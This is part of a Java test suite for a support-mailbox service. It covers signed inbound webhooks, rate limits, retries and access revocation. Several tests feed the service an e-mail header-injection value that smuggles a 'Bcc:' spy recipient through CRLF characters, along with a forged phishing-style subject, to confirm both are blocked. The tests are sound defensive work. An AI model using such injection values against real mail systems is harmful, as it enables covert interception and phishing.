        ObjectNode stranger = message("curieux.inconnu@exemple.com", "Re: Remboursement [#" + reference + "]", "<X9@exemple.com>", "Je veux lire.");
        byte[] strangerBody = JSON.writeValueAsBytes(stranger);
        expect(mvc, signed(strangerBody, now, sign(strangerBody, now, SECRET)), 200, null);
        assertEquals(3, jdbc.queryForObject("SELECT message_count FROM support_mail_thread WHERE gate_hash=? AND id=?", Integer.class, gate, threadId));
        assertEquals(5, count("support_mail_thread"), "Hervé, his colleague's three messages, and the stranger");

        // Nothing typed adds a header or a recipient; no e-mail to Ouimoon itself; 10 000 characters at most.
        expect(mvc, compose(amina, UUID.randomUUID(), HERVE + "\r\nBcc: espion@exemple.com", "Votre dossier", "Bonjour"), 400, null, "recipient injection");
        expect(mvc, compose(amina, UUID.randomUUID(), "paul@ouimoon.com", "Votre dossier", "Bonjour"), 400, null, "own domain");
        expect(mvc, compose(amina, UUID.randomUUID(), HERVE, "Votre dossier", "a".repeat(10_001)), 400, null, "too long");
        expect(mvc, compose(amina, UUID.randomUUID(), HERVE, "   ", "Bonjour"), 400, null, "no subject");
        JsonNode composed = json(expect(mvc, compose(amina, UUID.randomUUID(), "Aline.Mballa@Gmail.com", "Votre dossier\r\nBcc: espion@exemple.com",
                "Bonjour Aline, votre dossier est complet."), 200, null));
        assertEquals("aline.mballa@gmail.com", outbox.sent.getLast().to());
        assertFalse(outbox.sent.getLast().subject().contains("\n"));
        assertFalse(outbox.sent.getLast().subject().contains("\r"));
        assertTrue(outbox.sent.getLast().headers().isEmpty());
        assertNotEquals(threadId, composed.get("threadId").asString());

        // Cloudflare refuses: 503 and « failed »; the same click later sends it once.
        outbox.failing = true;
        UUID retry = UUID.randomUUID();
        expect(mvc, answer(amina, threadId, retry, "Votre remboursement est parti."), 503, null, "provider down");
        assertEquals("failed", jdbc.queryForObject("SELECT send_state FROM support_mail_message WHERE gate_hash=? AND request_key=?", String.class, gate,
                retry.toString()));
        outbox.failing = false;
        int before = outbox.sent.size();
        JsonNode retried = json(expect(mvc, answer(amina, threadId, retry, "Votre remboursement est parti."), 200, null));
        assertEquals("sent", retried.get("state").asString());
        assertEquals(before + 1, outbox.sent.size());

        // An address Cloudflare could not authenticate may be a third person's: the answer carries none of the sender's words.
        ObjectNode forged = message("victime.tierce@exemple.com", "Compte suspendu : confirmez sur http://piege.exemple", "<f1@exemple.com>", "Bonjour");
        forged.put("authenticated", false);
        byte[] forgedBody = JSON.writeValueAsBytes(forged);
        long forgedAt = clock.instant().getEpochSecond();
        expect(mvc, signed(forgedBody, forgedAt, sign(forgedBody, forgedAt, SECRET)), 200, null);
        JsonNode unverified = null;
        for (JsonNode t : json(expect(mvc, as(amina, get(BASE + "/threads")), 200, null)).get("threads")) {
            if ("victime.tierce@exemple.com".equals(t.get("correspondent").asString())) unverified = t;
        }
        assertNotNull(unverified);
        assertFalse(unverified.get("verified").asBoolean());
        assertTrue(thread.get("verified").asBoolean(), "Hervé's address was authenticated by Cloudflare");
        assertFalse(json(expect(mvc, as(amina, get(BASE + "/threads/" + unverified.get("id").asString())), 200, null))
                .get("messages").get(0).get("verified").asBoolean());
        expect(mvc, answer(amina, unverified.get("id").asString(), UUID.randomUUID(), "Bonjour, pouvez-vous préciser votre demande ?"), 200, null);
        assertEquals("Assistance Ouimoon [#" + unverified.get("reference").asString() + "]", outbox.sent.getLast().subject());

        // 40 a day per member: the 41st waits, with the time to wait.
        int already = jdbc.queryForObject("SELECT COUNT(*) FROM support_mail_message WHERE gate_hash=? AND direction='out' AND sender_account_id=?",
                Integer.class, gate, amina.person.account.toString());
        for (int i = already; i < SupportMailbox.MEMBER_DAILY; i++) {
            jdbc.update("INSERT INTO support_mail_message (gate_hash,id,thread_id,direction,sender_account_id,request_key,request_mac,send_state,subject_cipher,"
                    + "body_cipher,key_id,occurred_at) VALUES (?,?,?,'out',?,?,?,'sent',?,?,'assistance-locale',?)", gate, UUID.randomUUID().toString(), threadId,
                    amina.person.account.toString(), UUID.randomUUID().toString(), mac(), new byte[40], new byte[40], sql(clock.instant().minusSeconds(60)));
        }
        MvcResult limited = expect(mvc, answer(amina, threadId, UUID.randomUUID(), "Encore un message."), 429, "RATE_LIMITED");
        assertNotNull(limited.getResponse().getHeader("Retry-After"));
        // A refused first e-mail leaves no empty conversation behind (review of 13 December 2026).
        int conversations = count("support_mail_thread");
        expect(mvc, compose(amina, UUID.randomUUID(), "aline.mballa@gmail.com", "Votre dossier", "Bonjour"), 429, "RATE_LIMITED");
        expect(mvc(mailbox(null, SECRET)), compose(founder, UUID.randomUUID(), "aline.mballa@gmail.com", "Votre dossier", "Bonjour"), 503, null,
                "no Cloudflare key");
        assertEquals(conversations, count("support_mail_thread"));

        // Without the Cloudflare key nothing leaves, but the mailbox is still read; withdrawn, nothing at all.
        MockMvc keyless = mvc(mailbox(null, SECRET));
        expect(keyless, as(founder, get(BASE + "/threads")), 200, null);
        expect(keyless, answer(founder, threadId, UUID.randomUUID(), "Bonjour"), 503, null, "no Cloudflare key");
        expect(mvc, revoke(founder, aminaGrant), 204, null);
        expect(mvc, answer(amina, threadId, UUID.randomUUID(), "Bonjour"), 403, "ACTION_NOT_ALLOWED");
    }

    // ---- Helpers ----

    private ObjectNode message(String from, String subject, String messageId, String text) {
        ObjectNode node = JSON.createObjectNode();
        node.put("from", from); node.put("headerFrom", from); node.put("subject", subject); node.put("messageId", messageId);
        node.put("text", text);
        node.put("authenticated", true);
        return node;
    }
    private static String sign(byte[] body, long timestamp, String secret) {
        try {
            Mac mac = Mac.getInstance("HmacSHA256");
            mac.init(new SecretKeySpec(secret.getBytes(StandardCharsets.US_ASCII), "HmacSHA256"));
            mac.update((timestamp + ".").getBytes(StandardCharsets.US_ASCII));
            return HexFormat.of().formatHex(mac.doFinal(body));
        } catch (Exception e) { throw new IllegalStateException(e); }
    }
    private static RequestBuilder signed(byte[] body, long timestamp, String signature) {
        return post(INBOUND).contentType("application/json").content(body).header("X-Ouimoon-Timestamp", Long.toString(timestamp))
                .header("X-Ouimoon-Signature", signature);
    }
    private RequestBuilder give(Staff who, UUID account) {
        return as(who, post(BASE + "/access")).contentType("application/json").content("{\"accountId\":\"" + account + "\"}");
    }
    private RequestBuilder revoke(Staff who, String grant) {
        return as(who, post(BASE + "/access/" + grant + "/revocations")).contentType("application/json").content("{}");
    }
    private RequestBuilder answer(Staff who, String thread, UUID key, String text) {
        ObjectNode node = JSON.createObjectNode();
        node.put("key", key.toString()); node.put("text", text);
        return as(who, post(BASE + "/threads/" + thread + "/replies")).contentType("application/json").content(JSON.writeValueAsString(node));
    }
    private RequestBuilder compose(Staff who, UUID key, String to, String subject, String text) {
        ObjectNode node = JSON.createObjectNode();
        node.put("key", key.toString()); node.put("to", to); node.put("subject", subject); node.put("text", text);
        return as(who, post(BASE + "/messages")).contentType("application/json").content(JSON.writeValueAsString(node));
    }
    private int audits(String event, String actor, String object) {
        return jdbc.queryForObject("SELECT COUNT(*) FROM audit_event WHERE event_type=? AND actor_ref=? AND object_ref=?", Integer.class, event, actor, object);
    }
    private int deniedCount(UUID actor) {
        return jdbc.queryForObject("SELECT COUNT(*) FROM audit_event WHERE event_type='SUPPORT_MAIL_ACCESS_DENIED' AND outcome='DENIED' AND actor_ref=?",
                Integer.class, actor.toString());
    }
    private MockMvc mvc() { return mvc(support); }
    private MockMvc mvc(SupportMailbox service) {
        var beans = new DefaultListableBeanFactory();
        beans.registerSingleton("support", service);
        return MockMvcBuilders.standaloneSetup(new SupportMailController(beans.getBeanProvider(SupportMailbox.class)))
                .setControllerAdvice(new ApiExceptionHandler()).addFilters(new RequestDiagnosticsFilter()).build();
    }
    private int count(String table) {
        return jdbc.queryForObject("SELECT COUNT(*) FROM " + table + " WHERE gate_hash=?", Integer.class, gate);
    }
    private static JsonNode json(MvcResult result) { return JSON.readTree(body(result)); }
    private MockHttpServletRequestBuilder as(Staff who, MockHttpServletRequestBuilder builder) {
        return builder.header("Authorization", "Bearer " + new String(who.person.token)).header("X-Waka-Client-Instance", client)
                .header(ADMIN_HEADER, new String(who.adminToken));
    }
    private static MvcResult expect(MockMvc mvc, RequestBuilder request, int status, String code) throws Exception {
        return expect(mvc, request, status, code, null);
    }
    private static MvcResult expect(MockMvc mvc, RequestBuilder request, int status, String code, String why) throws Exception {
        MvcResult result = mvc.perform(request).andReturn();
        assertEquals(status, result.getResponse().getStatus(), () -> (why == null ? "" : why + ": ") + body(result));
        if (code != null) assertEquals(code, JSON.readTree(body(result)).get("code").asString(), why);
        return result;
    }
    private static String body(MvcResult result) {
        try { return result.getResponse().getContentAsString(StandardCharsets.UTF_8); }
        catch (IOException e) { throw new IllegalStateException(e); }
    }
    private static String mac() {
        byte[] bytes = new byte[32];
        new SecureRandom().nextBytes(bytes);
        return HexFormat.of().formatHex(bytes);
    }
    private static LocalDateTime sql(Instant value) { return LocalDateTime.ofInstant(value, ZoneOffset.UTC); }
    private Person signUp(String email) {
        UUID signup = emails.startSignup(email, PASSWORD, client);
        try (SessionGrant grant = emails.confirmSignup(signup, mailbox.code(), client)) { return new Person(grant.token().clone(), grant.accountId()); }
    }
    /** Enrolls the second factor, confirms it, then opens an administrative session, as the administration app does. */
    private Staff staff(Person person) {
        byte[] secret = decode(admin.enroll(person.token, client).secret());
        admin.confirmEnrollment(person.token, client, current(secret));
        clock.advance(31);
        try (var grant = admin.open(person.token, client, current(secret))) { return new Staff(person, secret, grant.token()); }
    }
    private String current(byte[] secret) { return Totp.code(secret, Totp.step(clock.instant()), Totp.DIGITS); }
    private static byte[] decode(String base32) {
        String alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567";
        var out = new ByteArrayOutputStream();
        int buffer = 0, bits = 0;
        for (char c : base32.toCharArray()) {
            buffer = (buffer << 5) | alphabet.indexOf(c); bits += 5;
            if (bits >= 8) { out.write((buffer >> (bits - 8)) & 0xff); bits -= 8; }
        }
        return out.toByteArray();
    }
    private static String required(String key) {
        String value = System.getenv(key);
        if (value == null || value.isBlank()) throw new IllegalStateException("LOCAL_TEST_CONFIGURATION_REQUIRED");
        return value;
    }
    private static final class Mailbox implements EmailSender {
        final List<Message> sent = new ArrayList<>();
        @Override public synchronized void send(Message message) { sent.add(message); }
        synchronized Message last() { return sent.getLast(); }
        synchronized char[] code() {
            var matcher = CODE.matcher(last().text());
            if (!matcher.find()) throw new AssertionError("NO_CODE_IN_LAST_EMAIL");
            return matcher.group(1).toCharArray();
        }
    }
    /** Cloudflare as seen by the server: it gives each e-mail a Message-ID, or refuses when {@code failing}. */
    private static final class Outbox implements EmailSender {
        final List<Message> sent = new ArrayList<>();
        volatile boolean failing;
        String lastId;
        @Override public void send(Message message) throws Exception { sendForId(message); }
        @Override public synchronized String sendForId(Message message) throws Exception {
            if (failing) throw new IllegalStateException("EMAIL_NOT_SENT");
            sent.add(message);
            lastId = "<cf-" + sent.size() + "-" + UUID.randomUUID() + "@ouimoon.com>";
            return lastId;
        }
    }
    private static final class MutableClock extends Clock {
        private final AtomicReference<Instant> time = new AtomicReference<>(Instant.parse("2026-12-04T09:00:00Z"));
        @Override public ZoneId getZone() { return ZoneOffset.UTC; }
        @Override public Clock withZone(ZoneId zone) { if (!ZoneOffset.UTC.equals(zone)) throw new IllegalArgumentException(); return this; }
        @Override public Instant instant() { return time.get(); }
        void advance(long seconds) { time.updateAndGet(value -> value.plusSeconds(seconds)); }
    }
}
